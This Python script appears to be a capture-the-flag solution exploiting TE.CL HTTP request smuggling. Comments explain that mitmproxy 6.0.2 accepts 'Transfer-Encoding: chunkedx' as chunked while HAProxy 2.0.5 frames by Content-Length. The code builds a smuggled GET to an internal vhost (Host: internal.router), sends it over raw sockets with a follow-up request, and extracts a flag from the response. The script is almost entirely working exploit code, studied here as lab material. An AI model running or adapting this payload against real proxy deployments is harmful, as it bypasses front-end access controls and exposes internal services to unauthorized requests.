# TE.CL request smuggling: mitmproxy 6.0.2 treats a TE header value "chunkedx" as chunked (substring match) and re-chunks the body,
# HAProxy 2.0.5 (legacy, non-HTX) does not and frames by Content-Length, so the chunk payload becomes a second request
# with Host: internal.router, routed to the internal vhost that serves /devices/flag/status.
import sys, re, socket, time, urllib.parse
u = urllib.parse.urlparse(sys.argv[1])
inner = (b'GET /devices/flag/status HTTP/1.1\r\nHost: internal.router\r\n'
         b'Content-Length: 7\r\n\r\n')          # swallows "\r\n0\r\n\r\n", the tail of the re-chunked body
chunk = b'%x\r\n%s\r\n0\r\n\r\n' % (len(inner), inner)
size_line = len(b'%x\r\n' % len(inner))
smuggle = (b'POST /login HTTP/1.1\r\nHost: x\r\nContent-Length: %d\r\n'
           b'Transfer-Encoding: chunkedx\r\n\r\n' % size_line) + chunk
follow = b'GET /login HTTP/1.1\r\nHost: x\r\n\r\n'
for attempt in range(5):
    s = socket.create_connection((u.hostname, u.port), timeout=5)
    s.sendall(smuggle)
    time.sleep(0.5)
    s.sendall(follow)
    data = b''
    end = time.time() + 5
    try:
        while time.time() < end:
            d = s.recv(65536)
            if not d: break
            data += d
            if b'FLAG{' in data and b'}' in data.split(b'FLAG{', 1)[1]: break
    except socket.timeout:
        pass
    s.close()
    m = re.search(rb'FLAG\{[^}]+\}', data)
    if m:
        print(m.group(0).decode()); sys.exit(0)
sys.exit('no flag: ' + data[:600].decode(errors='replace'))
